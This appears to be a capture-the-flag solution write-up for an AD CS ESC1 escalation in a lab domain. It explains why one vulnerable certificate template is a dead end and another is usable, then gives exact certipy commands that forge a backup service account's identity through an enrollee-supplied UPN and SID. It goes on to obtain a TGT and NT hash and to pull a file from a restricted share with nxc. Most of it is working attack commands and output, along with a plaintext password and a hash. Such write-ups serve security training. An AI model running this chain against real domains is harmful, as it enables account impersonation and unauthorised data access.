# Template NWFIN-WebServer-Legacy on NWFIN-ISSUING-CA01 — flag{adcs_esc1_svcbackup_41be}

**Template:** `NWFIN-WebServer-Legacy`. **CA:** `NWFIN-ISSUING-CA01`. The other ESC1 hit,
`NWFIN-VPN-Remote`, is a dead end here: the only `Enroll` ACE on it is
`S-1-5-21-771842190-3395017442-1130774510-4417`, owner rights, in
`certipy/template-attrs-vpn.txt`, and `recon/objectsid.txt` resolves that to
`GG-VPN-Remote`. `mgomez` is in `Domain Users` and `GG-PrintRoom` only
(`recon/groups.txt`), so a `certipy req` against it comes back
`CERTSRV_E_ENROLL_DENIED` before anything else matters.

`NWFIN-WebServer-Legacy` grants enrollment to `Domain Users`, which covers `mgomez`. Its
attributes make it ESC1 in the plain sense:

```
msPKI-Certificate-Name-Flag: 1     (ENROLLEE_SUPPLIES_SUBJECT)
pKIExtendedKeyUsage: 1.3.6.1.5.5.7.3.2, 1.3.6.1.5.5.7.3.1   (client + server auth)
msPKI-RA-Signature: 0
Request Disposition: Issue
```

Schema v2, `Enforce Encryption for Requests: Enabled`, so the request must be sealed — certipy
does that by default over RPC. Web enrollment being off on both HTTP and HTTPS
(`certipy/find-vulnerable.txt`) rules out `/certsrv`, and the config string from
`certipy/ca-config.txt` is `NWFIN-CA01.corp.nwfin.local\NWFIN-ISSUING-CA01`.

## Request

```sh
certipy req -u mgomez@corp.nwfin.local -p 'Sunset!2026#Rooms' -dc-ip 10.30.5.10 \
  -ca 'NWFIN-ISSUING-CA01' -template 'NWFIN-WebServer-Legacy' \
  -upn 'svc_backup@corp.nwfin.local' -sid 'S-1-5-21-771842190-3395017442-1130774510-1153'
```

`-upn` is the enrollee-supplied subject: the SAN `otherName` becomes
`svc_backup@corp.nwfin.local` instead of `mgomez`. The object SID is
`S-1-5-21-771842190-3395017442-1130774510-1153` (`recon/objectsid.txt`); `mgomez`'s own is
`...-4462`, so without `-sid` the SID in the SAN stays the contractor's and the KDC resolves
the certificate to the wrong account. `svc_backup` is in `GG-Backup-Operators`
(`recon/nxc.txt`), which is why it is the target over any other user.

Result: `Request ID 5841`, `Got certificate with UPN 'svc_backup@corp.nwfin.local'`, saved to
`svc_backup.pfx`. The first attempt in `post/01-req.txt` is against `NWFIN-VPN-Remote` and
dies on `CERTSRV_E_ENROLL_DENIED` (0x80094012) before any key material is produced. The
issued cert on the second attempt shows
`othername: UPN::svc_backup@corp.nwfin.local, DirName:/CN=svc_backup/...`.

## Authenticate

```sh
certipy auth -pfx svc_backup.pfx -dc-ip 10.30.5.10 -username svc_backup -domain corp.nwfin.local
```

`[*] Got TGT`, ccache in `svc_backup.ccache`, and the NT hash
`6f2c1b8d47a09e35c0d9184ba7e6f310` recovered from the PKINIT PAC. The `-username`/`-domain`
pair is needed so PKINIT builds the right principal from the SAN rather than guessing from
the pfx label.

## Loot

```sh
export KRB5CCNAME=svc_backup.ccache
nxc smb 10.30.5.22 -k --use-kcache -d corp.nwfin.local --share backup-prod --get-file 'esc1-proof.txt' ./esc1-proof.txt
```

`backup-prod` is `READ` for `svc_backup` and not for `mgomez`. File contents:

```
flag{adcs_esc1_svcbackup_41be}
```

Ticket `HD-41822` says contractors must not be added to `NWFIN-ADMINS`; nothing in this path
touches group membership, which is the point — the privilege comes from the SAN, not from
directory writes.
